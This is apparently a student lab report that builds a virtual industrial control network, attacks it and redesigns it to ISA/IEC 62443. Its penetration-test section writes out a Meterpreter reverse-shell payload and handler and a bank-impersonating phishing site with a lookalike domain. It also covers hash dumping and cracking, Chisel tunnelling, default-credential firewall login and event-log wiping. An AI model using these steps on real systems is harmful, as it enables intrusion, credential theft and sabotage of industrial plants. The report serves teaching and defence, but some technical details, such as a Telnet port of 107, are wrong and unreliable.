# 3.1	ORIGINAL NETWORK DESIGN<br>
Our first IACS (Industrial Automated Control System) network design (Figure 4) was inspired by the test network Pascal Ackerman built (Figure 5) in Chapter 3 of his book Industrial Cybersecurity [1].<br>
![Original IACS Network Design](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/firstnet.png)<br>
_Figure 4 Original IACS Network Design_<br>

![Pascal Ackerman's Virtual Test Network](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/ackerman_design.png)<br>
_Figure 5 Pascal Ackerman's Virtual Test Network_<br>

We decided to keep the three zones present in Ackerman’s design, which includes a Public Network, an IT (Information Technology) / Business Network, and an OT (Operational Technology) / ICS (Industrial Control System) Network. By simplifying the design and cutting down on the number of machines required, our virtual network was easier to set up and run on a single host computer while still maintaining core functionality.<br><br>
## 3.1.1	Public Network<br>
In the Public Network, we opted to use a pfSense firewall appliance as the gateway between our IACS network and the public internet. We also situated an attacker machine, running Kali Linux (an industry standard pen Linux distribution [6]) on the public network. This machine was used to conduct our penetration test (Section 3.3).<br>
## 3.1.2	IT Network<br>
On the inside, directly behind the firewall, we have our IT / Business Network. Here, we installed two workstations running Microsoft’s Windows 7 Enterprise operating system (OS) with Windows Update disabled. The first is a Business Workstation and the second is an Engineering Workstation. As can be seen in the diagram (Figure 4), the Engineering Workstation has two NICs (Network Interface Cards) – one is connected to the IT Network, and one to the OT Network. With this setup, the Engineering Workstation is able to access the IT Network and the Internet, and also program the plant control equipment.<br>
While running an older version of Windows might seem to be an oversight, it is actually intentional, as the majority of control system environments run outdated software and disable auto-patching in favour of system availability and uptime [7] (“if it ain’t broke, don’t fix it” mentality).<br>
## 3.1.3	OT Network<br>
Finally, in the OT Network, we placed a Modbus TCP Server to act as a PLC (Programmable Logic Controller). This device’s functionality will be simulated by a Python script called PyModbus running on a Kubuntu Linux host. PyModbus is able to simulate the Modbus protocol stack and supports both client and server functionality [8]. While we would have preferred to set up and connect a real PLC to our network, the simulated version will do simply fine, and adds the benefit of making our test network more accessible for those who may wish to recreate it.<br>
During the penetration test, our goal was to compromise the network down to the OT level, where we would be able to read and write register values to the simulated Modbus PLC. If we were to do this in a real world IACS plant environment, whatever physical process the PLCs were controlling (e.g., gas flow valves, nuclear centrifuges) would be completely under our control.<br>
# 3.2	CREATING THE ORIGINAL VIRTUAL NETWORK<br>
Our simulated network environment was built in VMware Workstation 16 Pro, which allowed us to create virtual networks completely segmented from one another. For the purposes of the initial test network, we created three of these virtual networks: one public, one for IT, and one for OT. Our final and improved design makes use of five networks (adding an IDMZ and Bridge Network), which will be discussed more in Section 3.7 (Improved Network Design).<br>
## 3.2.1	Simulated Public Network<br>
The simulated Public Network was created using a NAT (Network Address Translation) virtual adapter in VMware. By doing this, the network has access to the public internet via VMware’s NAT routing capabilities (guest OSes may communicate with and use the host machine’s network connection). We chose a Private Class C network range for this subnet (192.168.50.0/24), as we did not require a great many addresses. This also kept the networking simple and easy to follow, as all our subnets were /24 Class C Private networks in this design.<br>
VMware assumed the role of default gateway to the public internet and occupied the 192.168.50.1 address. We assigned the 192.168.50.10 address to our pfSense gateway firewall, and 192.168.50.50 to our Kali Linux machine.<br>
## 3.2.2	Simulated IT and OT Networks
Both the virtual IT and OT networks were configured as host-only networks in VMware. This meant that VMware would not do any address translation, and guest machines located in the subnets would only be able to communicate with other guest machines in that same subnet. The IT Network was assigned the 10.10.10.0/24 subnet, and the OT Network was assigned the 172.16.0.0/24 subnet.<br>
In the IT segment, the Business Workstation was assigned the 10.10.10.200 IP address, and the Engineering Workstation the 10.10.10.201 address. In the OT segment, the second NIC on the Engineering Workstation got the 172.16.0.20 address, and the Modbus Server was assigned 172.16.0.101.
Since our pfSense firewall had two NICs (Network Interface Cards), one residing in the Public Network and one in the IT Network, it acted as the gateway for our workstation machines and allowed them to access the internet.<br>
## 3.2.3	Installing and Configuring Systems<br>
To simplify the process of creating and configuring all systems for both the original and the improved virtual networks, we created a configuration document. This document provides step-by-step instructions for creating the networks in VMware, as well as for installing and setting up all guest machines. It also provides links to where we downloaded our virtual machine images. The document is appended to this report (see Appendix).<br>
# 3.3	PENETRATION TEST<br>
To identify problems and vulnerabilities with our network, we first need to try and hack into it. Penetration testing is the most common method used in the industry to create an attack scenario, break into systems when it is convenient and in a controlled environment, and then report findings and harden the systems based on them.<br>
A quick attempt to access the devices inside the network shows that, since NAT (Network Address Translation) and a firewall are used, none of the devices can be directly connected to and scanned for. So, to access the inside network, we must find another way. We will follow Lockheed Martin’s Cyber Kill Chain [2] to plan and execute the attack.<br>
### 3.3.1	Reconnaissance (Phase 1)<br>
Social Engineering can be used to trick the employees into clicking on or installing malicious software that can permit us to access the system. From there, we can try to escalate our access and gain full control of our target system.<br>
Let us assume for this experiment that we found one of the employees through LinkedIn, and through some digging we found he has contacted the TD Bank support on Twitter, asking for help.<br>
LinkedIn also often allows you to access information like work email and the phone number of your target, which could be used later in our process and/or planning phase.<br>
### 3.3.2	Weaponization (Phase 2)<br>
We created a mock phishing website to trick one of the employees to download our malicious payload that gave us a reverse shell, granting access to the devices inside.<br>
The payload that we transferred to the victim’s computer was a Meterpreter Reverse TCP Shell. This virus granted us privilege escalations in Windows devices easily and gave us access to many tools like screen sharing and password hash dumping. To generate this payload, we ran the command:<br>
```
$ msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=192.168.50.50 LPORT=42069 -f exe -o /ICS_Vuln_Lab/PhishingWebsite/CoolCouchClub.exe
```
<br>Here, the 192.168.50.50 IP is my Kali device’s public IP and 42069 is the port that we will be listening on. Our payload was named ‘CoolCouchClub.exe’, which will make sense when you see the website further in the document.<br>
The plan for the website is for it to be a Bank website impersonation, telling the victim to download a malicious file for extra “Cool Features”.<br>
You can download the website we made and run it with:<br>
```
$ git clone https://github.com/d0ntblink/ICS_Vuln_LAB.git 
$ cd ICS_Vuln_LAB/PhishingWebsite 
$ python -m http.server 80 
```
![Phishing Website](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/phishingwebsite.png)<br>
_Figure 6 Phishing Website_<br>

Now that the website is up, there are tons of ways to deliver the link to the victim. Buying domains nowadays is quite easy and cheap. And IANA (Internet Assigned Numbers Authority) has recently started to add support for other languages and characters as possible TLDs (Top Level Domains) and domain addresses.<br>
![TD Bank Phishing Domain Name](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/fakedomain.png)<br>
_Figure 7 TD Bank Phishing Domain Name_<br>

At the time of writing, you can purchase the tdbänk.com domain for just 10 euros for the first year. This would be a perfect phishing domain for an unsuspecting employee who is under pressure receiving an email about an urgent bank problem or a new bonus that they only have a few hours to redeem.<br>
The next step was to set up our listener to find out when our bait is taken and continue from there:<br>
```
$ sudo msfconsole 
$ use exploit/multi/handler 
$ set payload windows/x64/meterpreter_reverse_tcp 
$ set LHOST 192.168.50.50 
$ set LPORT 42069 
$ exploit
```
<br>This enabled a listener on our Kali device, listening on port 42069 (the same port that our payload tries to contact to), waiting for our bait to be taken.<br>
### 3.3.3	Delivery (Phase 3)<br>
The delivery can be done in lots of ways. You could set up an email service on the domain that we showed earlier, and send an email to the employee’s work email, telling him about TD Bank’s new website that he should check out for bonuses and such to get him to download the malicious software on his work computer.<br>
### 3.3.4	Exploitation and Installation (Phases 4 & 5)<br>
The victim, due to improper training and direct access on a critical machine like the Engineering Workstation, downloaded our payload off the website and our handler on the Kali machine showed us that we are connected to the victim computer.<br>
The payload gave us access to a reverse shell software called Meterpreter. There are different forms and versions of Meterpreter with different tools and required access. Luckily, we are used a more capable version that has many tools and functionalities built in.<br>
### 3.3.5	Command and Control (Phase 6)<br>
Now that we had full access to a device inside the network, we could try a few things. The version of Meterpreter that we are using allows to easily escalate our privilege by using getsystem command.<br>
![Privilege Escalation](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/getadmin.png)<br>
_Figure 8 Privilege Escalation_<br>

Now that we had full administrator access, we could pretty much do anything we wanted. The first problem was all the industrial device management software, especially on Windows, require GUI (Graphical User Interface) access to configure. For that we know we had to create an RDP (Remote Desktop Protocol) or VNC (Virtual Network Computing) connection to our victim’s computer. For the sake of experimentation and making it harder for us, we chose to go with RDP.<br>
The second problem was that since the engineering station is under a NAT connection, there is no way for us to access it through the public internet, unless the firewall is configured to forward the correct ports. By default, this is not the case, so we had to work around that.
First, we needed to find the private IP address for the Engineering Workstation.<br>
```
meterpreter > shell 
$ ipconfing 
```
![NICs and IPs](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/win_ipconfig.png)<br>
_Figure 9 NICs and IPs_<br>

This showed us that the engineering station has two NICs connected to two different networks. One is connected to the 10.10.10.0/24 network with the 10.10.10.2 gateway, and the other is on the 172.16.0.0/24 network. Since the 172.16.0.0/24 has no gateway, it is safe to assume it is not connected to the edge router.<br>
After that we checked if the firewall is properly blocking the ports.<br>
Open a new terminal and add the custom route to Kali so it knows what to do with the Engineering Workstation’s private IP:<br>
```
$ ip route add 10.10.10.0/24 via 192.168.50.10 dev eth0
```
This command allowed to ping the gateway at 10.10.10.2 and see if it is being blocked or not.<br>
![Pings Fail](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/pingfail.png)<br>
_Figure 10 Pings Fail_<br>

As we assumed, the firewall was blocking all outside access to the Engineering Workstation, so we had to find a way to modify the rules in the router/firewall.<br>
But before that, we enabled the RDP services on the victim’s machine, so it accepts RDP requests. In a opened Windows shell type:<br>
```
$ reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
```
For RDP connection, we also needed a username and a corresponding password. So, we used the Meterpreter ‘hashdump’ command to grab the NLTM hashes of Windows password. We saved the hashes to we could crack them later using software such as Hashcat, John the Ripper, or Mimkatz.<br>
To get the password hashes, you go back to the Meterpreter session and type:<br>
```
meterpreter > hashdump
```
![NTLM Hashes](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/hashdump.png)<br>
<br>_Figure 11 NTLM Hashes_<br>

Copy and paste the hashes into a hashdump.txt file and open a new terminal to run Hashcat with:<br>
```
$ hashcat -m 1000 -a 0 -o cracked.txt hashdump.txt possiblepass 
$ cat cracked.txt
```
![Hashcat at Work](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/crackedpass.png)<br>
<br>_Figure 12 Hashcat at Work_<br>

We cracked it: the password for IEUser is “Passw0rd!”.<br>
After that we moved on to the next step and tried to figure out how to modify the firewall rules. All the routers or firewalls have a local administration webpage that you can access from a local network. Even if our Kali machine is not technically on the inside network, since we have a compromised a machine inside with full access, we can try and tunnel to the webpage.<br>
First, we tested our hypothesis by scanning the ports on the gateway, and since we were already there, we scanned the whole network.
To scan a remote network, you can use one of Meterpreter’s awesome tools called ‘autoroute’.<br>
```
$ sessions -i 1 
meterpreter > run post/multi/manage/autoroute
```
![Autoroute Doing Work](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/autoroute.png)<br>
_Figure 13 Autoroute Doing Work_<br>

From there, we used a port scan module to search both networks for devices and open ports. For this experiment we were looking for a configuration webpage running on port 80 or 443, and a Modbus service running on port 502.<br>
```
meterpreter > background 
$ use auxiliary/scanner/portscan/tcp 
$ set ports 80,443,502 
$ set rhosts 10.10.10.0/24 
$ run
``` 
![Open Ports in 10.10.10.0/24 Network](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/openports10.10.10.0.png)<br>
_Figure 14 Open Ports in 10.10.10.0/24 Network_<br>

```
$ set rhosts 172.16.0.0/24 
$ run 
```
![Open Ports in 172.16.0.0/24 Network](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/openports172.16.0.0.png)<br>
_Figure 15 Open Ports in 172.16.0.0/24 Network_<br>

Our hypothesis was correct! a webservice was running on 10.10.10.2. We also found a Modbus device running on 172.16.0.101.<br>
To access the local-only configuration webpage, we used Chisel. Chisel is an open-source software that can be used to tunnel a port through an SSH (Secure Shell Protocol) connection [9].<br>
Use the background command to push the Meterpreter session to background but still keep it open. This allows you to download the Chisel versions for Windows and Linux.<br>
```
$ Wget https://github.com/jpillora/chisel/releases/download/v1.7.6/chisel_1.7.6_windows_amd64.gz && wget https://github.com/jpillora/chisel/releases/download/v1.7.6/chisel_1.7.6_linux_amd64.gz 
$ 7z e chisel_1.7.6_linux_amd64.gz && 7z e chisel_1.7.6_windows_amd64.gz
```
Next, we opened a new terminal and set up a Chisel instance as a server on our Kali machine, waiting for the tunneled traffic.<br>
```
$ ./chisel server --reverse --port 9001
```
After that we uploaded the Windows version to the victim’s machine and ran it as a client.<br>
```
$ sessions -i 1
meterpreter > upload ./chisel.exe C:/Windows/system32/chisel.exe 
meterpreter > shell 
$ cd C:/Windows/system32/ 
$ chisel.exe client 192.168.50.50:9001 R:9000:10.10.10.2:443
```
With this command, Chisel is mirroring the connection on port 443 (HTTPS packets) from the router/firewall to our Kali machine’s port 9000 through 9001. Quite confusing, but it works wonderfully.<br>
![Chisel on Kali Machine](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/kalichisel.png)<br>
_Figure 16 Chisel on Kali Machine_<br>

With the connection established, we opened a new terminal and tested if we had access to the router’s configuration page.<br>
```
$ firefox https://localhost:9000 & 
```
Voilà!! We got access to the configuration page.<br>
![pfSense Login Page](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/pfsenseloginpage.png)<br>
_Figure 17 pfSense Login Page_<br>

Here we could see that the organization is using pfSense firewalls to protect their network. Before we could modify the rules, we needed to access the administration page. Our first thought was to see if the username and password that we cracked earlier would work, but that failed. After a bit of research and digging through documentations we found out that a new installation of pfSense firewall comes with the default username password of “admin” and “pfsense”.<br>
![pfSense Default Username and Password](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/pfsensedefault.png)<br>
_Figure 18 pfSense Default Username and Password_<br>

Voilà! The lazy Sysadmin never bothered to change the default username and password. This is more common that you might think, due to the “it’s in the protected network why should we care” attitude. From here we could add a new rule to port forward RDP packets on port 3389.<br>
![RDP Rule Added](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/RDPruleadd.png)<br>
_Figure 19 RDP Rule Added_<br>

Almost at the promised land, we needed to see if our hard work paid off and if we could establish an RDP connection to the Engineering Workstation.
For the RDP connection from Kali, we will be using the open-source software Remmina [10].<br>
![RDP Connection is Successful](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/RDPreadcoil.png)<br>
_Figure 20 RDP Connection is Successful_<br>

### 3.3.6	Actions on Objections (Phase 7)<br>
Now that we had RDP access to the victim’s machine and also knew the IP for the Modbus server, it was as easy as opening the Modbus management software (EasyModbusTCP in our case) and starting to read and write coils. At this point we had full control over all the IT and OT devices.<br>
### 3.3.7	Clean Up<br>
Every good hacker cleans up after themselves. It is important to wipe processes and logs before leaving, so it is much harder for the security team to detect the intrusion, or the authorities to track the attack back to you. Since this simple network does not have any syslog servers, we just needed to do a quick wipe on the victim machine.<br>
```
$ sessions -i 1 
meterpreter > shell 
$ rm C:/Windows/system32/chisel.exe 
$ exit 
meterpreter > search -f CoolCouchClub.exe 
meterpreter > clearev
```
### 3.3.8	Attack Summary<br>
![Attack Summary Diagram](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/attack_summary.png)<br>
_Figure 21 Attack Summary Diagram_<br>

1. We set up a phishing website containing the payload.
2. Victim downloaded and executed the payload.
3. We used the compromised host to tunnel HTTPS traffic through it to our machine and access the firewall local configuration page to enable SSH and RDP.
4. We used RDP to remotely modify the PLC program.
# 3.4	NETWORK ASSESSMENT<br>
## 3.4.1	Risk Management<br>
Cybersecurity risk assessments establish the foundation required for IACS system design [3]. The output of this standard is a Zone and Conduit model and associated Risk Assessments and Target Security Levels (Figure 22). These are then documented and are used as the first step in improving IACS security.<br>
For this section, we used ISA/IEC 62443-3-2 and ISA/IEC 62443-3-3 standards to design our improved network with specified Zones and Conduits (Figure 22).<br>
![Risk Management Workflow](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/post_assessment.png)<br>
_Figure 22 Risk Management Workflow [3]_<br>

#### 3.4.1.1	Identify Network Assets<br>
Even though our small network (Figure 23) does not have many devices and systems in it, it is still important to identify all the assets. This process simplifies later steps, which require categorized and inventoried devices and systems.<br>
![Our Original IACS Network](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/firstnet.png)<br>
_Figure 23 Our Original IACS Network_<br>

**Hardware and Devices**<br>
Business Workstation: This computer running Windows 7 Enterprise is used for typical IT and business tasks. Attackers could exfiltrate confidential data from this computer or use it as a device to pivot from and infiltrate further into the network.<br>
Engineering Workstation: This machine is also running Windows 7 Enterprise and is used for programming and monitoring IACS (Industrial Automation Control Systems) and Industrial devices. This machine cannot under any circumstances be compromised since the workstation gives total access to all the field devices. A threat actor could easily cause major damage by compromising this workstation and messing with the function of the plant.
Modbus TCP Server: This device is a controller responsible for field devices. It is often directly connected to and programmed by an engineering workstation.<br>
**Software**<br>
pfSense Firewall: This device is currently acting as our main router and the connection between the outside and inside networks. The firewall is our only line defense between an attacker and anything in the network. If this Firewall is ever to be compromised, the security of the whole network would be compromised. Luckily, pfSense is a software running directly on top FreeBSD, one of the most secure Operating Systems (OS).<br>
OS: Both the business workstation and engineering workstation are running Windows 7. This old OS is no longer supported by Microsoft and is not receiving any security updates. Many dangerous exploits will possibly run on a machine using this version of Windows.<br>
Business Software: The Business workstation has typical business-related software installed. Some examples are email client, web browser, document viewer, etc. Since they are often vulnerable, these software can be used as passage for the attacker to gain access to the network.<br>
Industrial Software: Modbus servers are usually running specialized proprietary software. In our sample network, the server is running a python program simulating a Modbus server on a Kubuntu Linux machine.<br>
**Protocols**<br>
Modbus TCP: Modbus is the most widely used ICS protocol, mainly because it is a proven and reliable protocol, simple to implement, and open to use without any royalties [1]. This protocol is built on a request and reply framework. Since the protocol is old and open to use, it is very well studied. Modbus does not require any form of authorization or authentication for requests, so a threat actor could easily read/write the memory and I/O banks. Modbus TCP uses port 502.<br>
**SMTP/IMAP:** The protocols used for sending emails. Emails are not encrypted and are sent in clear text. Threat actors often use emails for phishing attempts or to send malicious files to employees. IMAP uses port 143 and SMTP uses port 25.<br>
**HTTP:** The protocols used to access websites on the internet with a browser. This protocol is not encrypted and displays information in clear text. Uses port 80.<br>
**HTTPS:** Like HTTP, but it uses TLS and SSL encryption to increase confidentiality and integrity. This is a double-edged sword, since the Firewall cannot scan the files or websites accessed using this protocol. Uses port 443.<br>
**FTP:** The File Transfer Protocol is an unencrypted protocol mainly used to upload and download files in a network. It is often used to transfer update files and configurations. Uses ports 20/21<br>
**FTPS:** Like FTP, but it uses TLS and SSL encryption to increase confidentiality and integrity. Uses ports 989/990.<br>
**Telnet:** This protocol is used to remotely access device shell command interfaces for configuration. Telnet is not encrypted. Uses port 107. There is a Telnet over TLS/SSL that is encrypted and uses 992, but it has been replaced by SSH.<br>
**SSH:** Like Telnet, but it is fully encrypted to increase confidentiality and integrity. Uses port 22.<br>
**ICMP:** Internet Control Message Protocol echo request, also known as ping, is used to test reachability of devices on the network using their IP address. Often used in DoS (Denial of Service) or DDoS (Distributed Denial of Service) attacks. Can also be used for data exfiltration, as the “hello” message contents of the packet may be replaced.<br>
SMB: Microsoft’s protocol used in their proprietary file sharing network. Known for having many vulnerabilities, such as EternalBlue.
### 3.4.1.2	Identify the System Under Consideration (SUC)<br>
**IT Network**<br>
The IT network and its devices/systems severely lack security. New security appliances, and measures are needed to secure its core devices from outside the network.<br>
**OT Network**<br>
The OT network and its devices lack in security. This is further worsened because of the direct connection between the IT and OT Networks. Many of the OT devices have minimal or even no security measures, so they need to be isolated from the outside network.<br>
## 3.4.2	Perform a Cybersecurity Risk Assessment<br>
### 3.4.2.1	Partition SUC Into Zones and Conduits<br>
SUC (System Under Consideration) analysis shows there are two main networks: IT and OT, and devices in each of them share a similar risk tolerance level. Taking a deeper look at the IACS network highlights the lack of isolation between the IT and OT network.<br>
![IACS with New Zones and Conduits](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/firstnet_zones.png)<br>
_Figure 24 IACS with New Zones and Conduits_<br>

**Enterprise Zone**<br>
This zone is often populated with enterprise computers, personal computers, and mobile devices responsible for business related tasks. Device security in this zone is only partially controlled by the network. Since the devices in this zone differ in hardware and software, most of the security responsibility is put on the device owners. The accessibility of public and outside networks to this zone are required to satisfy the business needs of the IACS organization. A zero-trust policy should be implemented to protect the network.<br>
**Industrial Zone**<br>
Because of the specialized hardware, protocols, and software the device security in this zone is mostly controlled by the network. System and device security in the industrial zone is critical. The industrial zone should not have any direct communication with the enterprise network.
**Industrial Demilitarized Zone**<br>
This new addition to the initial design is created because of the vast difference in risk and structure of the other two zones. As discussed earlier, the Industrial Zone and Enterprise Zone differ greatly in their security requirements, but still need to be connected. An IDMZ allows a safe passage for information about the process to be sent to the Enterprise Zone for business administration. The IDMZ should only allow a connection from Industrial Network to Enterprise Network and not the other way around (publishing data model only). Since all the traffic will be channelled through the IDMZ, it is a good idea to implement security appliances inside for proper traffic inspection.<br>
**Enterprise Zone Connection to Wide Area Network (WAN)**<br>
This connection has not been changed much since the initial design to provide fast and easy connection for the business devices to the public WAN.<br>
**IDMZ Connection to Enterprise Zone and Industrial Zone**<br>
All traffic looking to travel between the Enterprise Zone and Industrial Zone must go through the IDMZ. The IDMZ will monitor, inspect, and filter the traffic using ACL rules and security policies defined in the IDMZ firewall.<br>
### 3.4.2.2	Create Countermeasures<br>
The next step is to implement countermeasures to address the zone-specific security vulnerabilities found in the assessment.<br>
![IACS with Secured Zones and Conduits](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/iacsnet_nosl.png)<br>
_Figure 25 IACS with Secured Zones and Conduits_<br>

**Security Onion SIEM**<br>
Security Onion is a SIEM (Security Information and Event Management) solution built on CentOS, is free and open-source, and is used for threat hunting, enterprise security monitoring, and log management. It includes TheHive, Playbook, Fleet, osquery, CyberChef, Elasticsearch, Logstash, Kibana, Suricata, Zeek, Wazuh, and many other security tools. Security Onion has been downloaded over 2 million times and is being used by security teams around the world to monitor and defend their enterprises [4].<br>
**Conpot Honeypot**<br>
Conpot is an ICS honeypot with the goal of collecting intelligence about the motives and methods of adversaries targeting industrial control systems [5]. This device is used in our network to lure attackers to the controlled environment and away from critical devices.
**pfSense IDMZ Firewall**<br>
This newly added Firewall will be based on the same software and platform as the edge firewall, but with much stricter rules and packet inspection.<br>
### 3.4.2.3	Document Cybersecurity Requirements and Assumptions<br>
**Enterprise Zone**<br>
This zone is often populated with enterprise computers, personal computers, and mobile devices responsible for business related tasks. Device security in this zone is only partially controlled by the network. Since the devices in this zone differ in hardware and software, most of the security responsibility is put on the device owners. The accessibility of public and outside networks to this zone are required to satisfy the business needs of the IACS organization. A zero-trust policy should be implemented to protect the network.<br>
Use of host-based antivirus and firewalls should be mandatory for all devices. Systems should always be kept up to date. User accounts on organizational electronic devices need to follow a set of account security best practices that will be provided later on in this document.<br>
**Industrial Zone**<br>
Because of the specialized hardware, protocols, and software the device security in this zone is mostly controlled by the network. System and device security in the industrial zone is critical. The industrial zone should not have any direct communication with the enterprise network.
Since the devices and protocols inside often use a trust by default policy, the network is responsible for scanning all the traffic and finding malicious activities.<br>
**Industrial Demilitarized Zone**<br>
This new addition to the initial design is created because of the vast difference in risk and structure of the other two zones. As discussed earlier, the Industrial Zone and Enterprise Zone differ greatly in their security requirements, but still need to be connected. An IDMZ allows a safe passage for information about the process to be sent to the Enterprise Zone for business administration. The IDMZ should only allow a connection from Industrial Network to Enterprise Network and not the other way around (publishing data model only). Since all the traffic will be channelled through the IDMZ, it is a good idea to implement security appliances inside for proper traffic inspection.<br>
Security Onion is a SIEM (Security Information and Event Management) solution built on CentOS, is free and open-source, and is used for threat hunting, enterprise security monitoring, and log management. It includes TheHive, Playbook, Fleet, osquery, CyberChef, Elasticsearch, Logstash, Kibana, Suricata, Zeek, Wazuh, and many other security tools. Security Onion has been downloaded over 2 million times and is being used by security teams around the world to monitor and defend their enterprises [4].<br>
The Security Operations Center (SOC) will use Security Onion to continuously monitor the traffic going through each zone and identify malicious activities. Security Onion also provides a framework and playbook for how to deal with threat actors in different situations.<br>
Conpot is an ICS honeypot with the goal of collecting intelligence about the motives and methods of adversaries targeting industrial control systems [5]. This device is used in our network to lure attackers to the controlled environment and away from critical devices.<br>
Our ICS (Industrial Control System) honeypot will show up as ICS controller when scanned. Since the Honeypot is in the unprotected IDMZ the attackers are more likely to attack it. Conpot is designed to keep logs of every attempt of scanning or breaking into to help the security team find the attacker’s motivation and goal.<br>
## 3.4.3	Foundational Requirements<br>
### 3.4.3.1	FR1 – Identification and Authentication Control (IAC)<br>
Every user, software, process, and device need to be authenticated through a trusted system before gaining access to any confidential data.
### 3.4.3.2	FR2 – Use Control (UC)<br>
The authenticated users need to be authorized for the tasks they want to achieve. The authorization level depends on each person’s associations and how much access their work requires.<br>
We have achieved FR1 and FR2 by adding user accounts with proper authorization on our VPN and Windows machines. Only the accounts made by the administrator will have access to inside devices and the administrator is the only person that can increase an account’s access inside the network. Accounts are categorized by privilege groups with some extra capabilities based on their need. Our strong AAA (Authentication, Authorization, and Accounting) policy will ensure everyone has enough access to complete their tasks, and that unused accounts are promptly terminated.<br>
### 3.4.3.3	FR3 – System Integrity (SI)<br>
The integrity of data and devices in the IACS system needs to be untouched. Periodic tests and evaluations are done to establish every system is working properly at all times.<br>
### 3.4.3.4	FR4 – Data Confidentiality (DC)<br>
Sensitive data in all states – at rest, in transit, or in use – need to be kept confidential. Eavesdropping and unauthorized read access could help attackers gain information that they require to attack.<br>
We achieved FR3 and FR4 by adding basic but powerful CIA (Confidentiality, Integrity, and Availability) principles. Replacing old, unencrypted protocols like Modbus with Modbus TCP/IP or using a VPN for remotely accessing the inside network replaces the old traffic with improved encrypted traffic to ensure CIA principles are respected.<br>
### 3.4.3.5	FR5 – Restricted Data Flow (RDF)<br>
Conduits need to restrict unnecessary data flow between zones. Network flow should be segmented, and the flow should be limited and restricted only to the needed traffic.<br>
We achieved FR5 by segmenting our subnets and networks for each zone. Devices in each zone are not directly connected to devices in the other zones, and all traffic should go through the firewall(s) before reaching its target.<br>
### 3.4.3.6	FR6 – Timely Response to Events (TRE)<br>
Security violations need to be monitored and dealt with in the shortest possible time frame. Authorities responsible for security breaches or violations must be chosen beforehand, so when an incident occurs the corrective actions are taken in a timely manner.<br>
We will provide an Incident Response plan with a list of responsible parties. This list will include a framework for defending against disasters and will define who is responsible for a planned recovery. Dealing with specific cybersecurity attacks are documented in Security Onion’s framework and playbook.<br>
### 3.4.3.7	FR7 – Resource Availability (RA)<br>
Availability in IACS is extremely important. Even a short period of downtime in a segment of the plant could cost millions of dollars for the organization. The network and systems need to be resilient against denial-of-service attacks. Services like SIS (Safety Instrumented Systems) should never be offline to ensure the safety of the operations.<br>
As discussed earlier, availability is a huge focus for any industrial organization. Downtime and production hiccups cost industrial organizations millions of dollars. We make sure of maximum uptime by stopping malicious attackers from messing with the production lines and network flow. This is achieved by having redundancy in the system and also implementing safeguards such as firewalls.<br>
## 3.4.4	Security Levels<br>
![Security Level Definitions](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/security_levels.png)<br>
_Figure 26 Security Level Definitions [3]_<br>

### 3.4.4.1	Capability Security Levels (SL-C)<br>
**Enterprise Zone**<br>
Although the capability security level for the enterprise can reach level 4, it is not advisable as the cost would be too high. The enterprise zone can tolerate a fair amount of risk, because it is designed with device security measures in mind. This zone will be mostly focused on and attacked by casual hackers, spam campaigns, and drive-by attacks. Also, downtime can be tolerated by the business if not too long. The capability of this zone is security level 2.<br>
**Industrial Zon**e<br>
The industrial zone should be our main security focus. Because of the low number of devices and their similarities, this zone can achieve security level 4.<br>
**IDMZ**<br>
The IDMZ’s security is especially important for us, since it’s the main connector to the industrial zone. The number of devices in IDMZ are low and always controlled, so this zone can achieve security level 4.<br>
### 3.4.4.2	Target Security Levels (SL-T)<br>
**Enterprise Zone**<br>
Because of the reason explained in SL-C, our security level goal for this zone is security level 1, with the mindset of improving toward security level 2.<br>
**Industrial Zone**<br>
Since this zone is our focus, we have high expectations for its security. Our target for this zone is security level 2, with the mindset of working toward security level 3.<br>
**IDMZ**<br>
As our main line of defense against unwanted traffic entering or exiting our industrial zone, the IDMZ needs to always stay under control. That is why our security goal for the IDMZ is on par with the industrial zone at security level 2, again with the mindset working toward security level 3.<br>
### 3.4.4.3	Achieved Security Levels (SL-A)<br>
Our redesigned network has improved on average 1 security level among all zones and networks.<br>
**Enterprise Zone**<br>
The new rules for the firewall, AAA, and ICA measures that were added to the design, have brought this zone to a security level of 1. We will continuously work toward security level 2 by adding a second DMZ between the public internet and enterprise zone.<br>
**Industrial Zone**<br>
The industrial zone is much more secure now that it is not directly connected to the outside world with the help of the newly added firewall. We are managing all the traffic going into and out of the zone closely with our SOC and are filtering unwanted traffic. New AAA implementations such as account management has been added to the Engineering workstation to ensure no unauthorized access is granted to the workstation. All remote access to the devices must now go through a VPN service and be secured. We have achieved security level 2 on our industrial zone and working toward security level 3.<br>
**IDMZ**<br>
This is our only new zone. We have added a SIEM system to monitor all the traffic and flag the malicious activities. Additionally, a SOC team will be on duty 24/7, fixing anything that needs manual override to make sure the operation is going smoothly. We have also added a honeypot the to the IDMZ to make sure even if the last barricades and safeguards are broken, the attacker may be lured in by our ICS honeypot – that looks and acts like a Modbus server – and tries to break into a machine that has no value to him. We achieved security level 3 in the IDMZ and, although necessary yet, we will try to achieve security level 4 after the aforementioned security level targets are achieved.<br>
## 3.4.5	Design Principles<br>
